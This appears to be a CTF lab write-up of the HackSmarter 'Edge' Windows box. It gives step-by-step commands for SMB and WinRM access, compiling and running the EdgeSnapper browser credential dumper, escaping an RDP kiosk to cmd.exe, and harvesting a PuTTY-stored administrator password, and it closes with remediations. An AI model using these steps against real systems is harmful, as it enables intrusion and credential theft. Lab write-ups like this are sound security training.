+++
date = '2026-12-16T21:43:04+03:00'
draft = false
title = 'Edge — HackSmarter'
tags = ["HackSmarter", "Windows", "Easy", "Assumed Breach", "SMB", "WinRM", "RDP", "EdgeSnapper", "Credential Dumping", "PuTTY", "Privilege Escalation", "CTF Writeup"]
feature = 'feature.png'
showTableOfContents = true
+++

## Overview

Edge is an easy HackSmarter assumed-breach lab set against Vantara, a Windows host. I started with credentials for `jmorris` and used them to enumerate SMB shares and gain WinRM access. Noticing that Microsoft Edge was running on the host, I uploaded **EdgeSnapper** and dumped saved browser credentials, which gave me access as `svc_vdi`. That account could log in over RDP, where a support shortcut in the dashboard let me launch a command prompt. From that shell I found a PuTTY configuration file containing credentials for `svc_vdi_mgmt`, a local administrator account, which gave me full control of the machine.

## Step 1: Reconnaissance and Enumeration

I began with a port scan against the target (10.1.155.32).

```
nmap -sV -sC -p- 10.1.155.32
```

```
PORT     STATE SERVICE       REASON          VERSION
135/tcp  open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
445/tcp  open  microsoft-ds? syn-ack ttl 126
3389/tcp open  ms-wbt-server syn-ack ttl 126
|_ssl-date: TLS randomness does not represent time
| rdp-ntlm-info:
|   Target_Name: VANTARAOPS
|   NetBIOS_Domain_Name: VANTARAOPS
|   NetBIOS_Computer_Name: VANTARAOPS
|   DNS_Domain_Name: VantaraOps
|   DNS_Computer_Name: VantaraOps
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-15T07:22:42+00:00
| ssl-cert: Subject: commonName=VantaraOps
| Issuer: commonName=VantaraOps
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
```

**Key Findings:**

- RPC (135), SMB (445), and RDP (3389) were exposed.
- The host identified itself as `VantaraOps` in the `VANTARAOPS` workgroup/domain context.
- This was an assumed-breach engagement, so I already had starting credentials for `jmorris`.

### SMB Enumeration

I checked which shares the supplied account could access.

```
nxc smb 10.1.155.32 -u jmorris -p '<REDACTED>' --shares
```

![](smb-shares.png)

The `VantaraOps` share was readable, so I connected to it for a closer look.

```
smbclient //10.1.155.32/VantaraOps -U jmorris
```

![](smb-share-contents.png)

## Step 2: Initial Access as jmorris

I tested the same credentials against WinRM and confirmed access.

```
nxc winrm 10.1.155.32 -u jmorris -p '<REDACTED>'
```

```
evil-winrm -i 10.1.155.32 -u jmorris -p '<REDACTED>'
```

![](winrm-jmorris.png)

The lab name hinted at the browser, so I checked whether Microsoft Edge was running.

```
Get-Process -Name msedge
```

![](msedge-process.png)

With Edge active, I decided to try recovering any saved credentials from it using **EdgeSnapper**.

## Step 3: Dumping Browser Credentials with EdgeSnapper

I cloned and compiled EdgeSnapper on my machine.

```
git clone https://github.com/Dragkob/EdgeSnapper.git
```

```
x86_64-w64-mingw32-g++ edgeSnapper.cpp -o edgeSnapper.exe -static -static-libgcc -static-libstdc++ -ldbghelp -lpsapi
```

Uploading the binary directly over WinRM gave me trouble, so I compressed it first, uploaded the archive, and extracted it on the target.

```
upload ~/hsm/edge/EdgeSnapper/PathBeta/edgeSnapper.zip
```

![](edgesnapper-upload.png)

```
Expand-Archive .\edgeSnapper.zip -DestinationPath . -Force
```

![](edgesnapper-extracted.png)

I ran the tool and it revealed cleartext credentials.

```
.\edgeSnapper.exe
```

![](edgesnapper-creds.png)

## Step 4: Lateral Movement to svc_vdi

I tested the recovered `svc_vdi` credentials against WinRM, but that account did not have remote management access.

```
nxc winrm 10.1.155.32 -u svc_vdi -p '<REDACTED>'
```

I checked RDP next and confirmed the credentials were valid there.

```
nxc rdp 10.1.155.32 -u svc_vdi -p '<REDACTED>'
```

![](rdp-svc-vdi.png)

I logged in over RDP and landed on the Plan Operations dashboard.

![](rdp-login-page.png)

![](rdp-dashboard.png)

The Support section contained a link that looked like a possible escape path.

![](support-link.png)

Clicking it opened the browser. After a couple of prompts, I was able to point it at `cmd.exe` and launch a command prompt, giving me command execution as `svc_vdi`.

![](browser-prompt.png)

![](cmd-execution.png)

## Step 5: Privilege Escalation

From the command prompt I switched to PowerShell and started enumerating the account. `svc_vdi` did not have any special privileges.

```
whoami /priv
```

![](svc-vdi-privs.png)

I checked the desktop but did not find anything useful.

![](svc-vdi-desktop.png)

The Documents folder contained a `putty.conf` file. PuTTY is commonly used for remote access, so I read the configuration looking for stored connection details.

![](putty-config.png)

The config file contained an SSH password for `svc_vdi_mgmt`.

![](putty-password.png)

I tested the recovered password against WinRM and it authenticated successfully.

```
nxc winrm 10.1.155.32 -u svc_vdi_mgmt -p '<REDACTED>'
```

![](winrm-svc-vdi-mgmt.png)

I opened a WinRM session as `svc_vdi_mgmt`.

```
evil-winrm -i 10.1.155.32 -u svc_vdi_mgmt -p '<REDACTED>'
```

Checking the account's privileges and group membership showed that it was part of the local Administrators group, giving me full administrative access to the machine.

```
whoami /priv
```

![](svc-vdi-mgmt-privs.png)

```
whoami /groups
```

![](svc-vdi-mgmt-groups.png)

## Conclusion

This lab showed how saved application credentials and a weak desktop workflow can turn an assumed-breach foothold into full system compromise:

1. I used the supplied `jmorris` credentials to enumerate SMB shares and gain WinRM access.
2. I identified a running Microsoft Edge process and dumped saved browser credentials with EdgeSnapper.
3. The recovered `svc_vdi` credentials granted RDP access to the Plan Operations dashboard.
4. I abused a support browser shortcut to launch `cmd.exe` and execute commands as `svc_vdi`.
5. A PuTTY configuration file in Documents exposed credentials for `svc_vdi_mgmt`.
6. `svc_vdi_mgmt` was a local administrator, giving me full control of the host.

To secure the environment, the following remediations are recommended:

- **Avoid storing credentials in browsers** on shared or privileged workstations, and disable password saving where it is not required.
- **Harden remote desktop environments** by removing shortcuts or workflows that can be abused to launch unintended applications.
- **Do not store plaintext passwords** in PuTTY configuration files or other local configuration artifacts.
- **Apply least privilege** so service accounts like `svc_vdi` do not have interactive desktop access paths that lead to credential exposure.
- **Protect local administrator accounts** with unique, strong passwords and monitor for new WinRM sessions and privilege use.
- **Audit endpoint credential stores** regularly and rotate credentials after exposure.
